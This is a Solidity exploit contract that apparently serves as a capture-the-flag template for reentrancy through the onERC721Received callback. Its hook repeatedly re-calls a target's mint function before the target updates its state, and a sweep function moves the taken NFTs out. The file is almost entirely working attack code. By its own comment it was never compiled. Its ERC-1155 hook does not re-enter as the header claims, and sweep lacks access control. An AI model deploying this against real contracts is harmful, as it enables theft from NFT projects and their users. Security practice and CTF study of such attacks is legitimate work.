// SPDX-License-Identifier: MIT
// Reentrancy through onERC721Received (safeTransferFrom / _safeMint). Same shape for ERC-1155.
// NOT compiled on the machine that wrote it (no solc there): run `forge build` once before a CTF.
pragma solidity ^0.8.20;

interface IMinter {
    function mint() external payable;             // rename to the target's function
}

contract NftReenter {
    IMinter public immutable target;
    uint256 public rounds;
    uint256 public maxRounds;

    constructor(address t) {
        target = IMinter(t);
    }

    function pwn(uint256 n) external payable {
        maxRounds = n;
        target.mint{value: msg.value}();
    }

    function onERC721Received(address, address, uint256, bytes calldata) external returns (bytes4) {
        if (rounds < maxRounds) {
            rounds++;
            target.mint();                        // re-enter before the target finished its bookkeeping
        }
        return this.onERC721Received.selector;    // 0x150b7a02
    }

    function onERC1155Received(address, address, uint256, uint256, bytes calldata) external pure returns (bytes4) {
        return 0xf23a6e61;                        // onERC1155Received selector
    }

    // move the loot out afterwards
    function sweep(address nft, uint256 id, address to) external {
        (bool ok,) = nft.call(abi.encodeWithSignature("transferFrom(address,address,uint256)", address(this), to, id));
        require(ok, "sweep failed");
    }
}
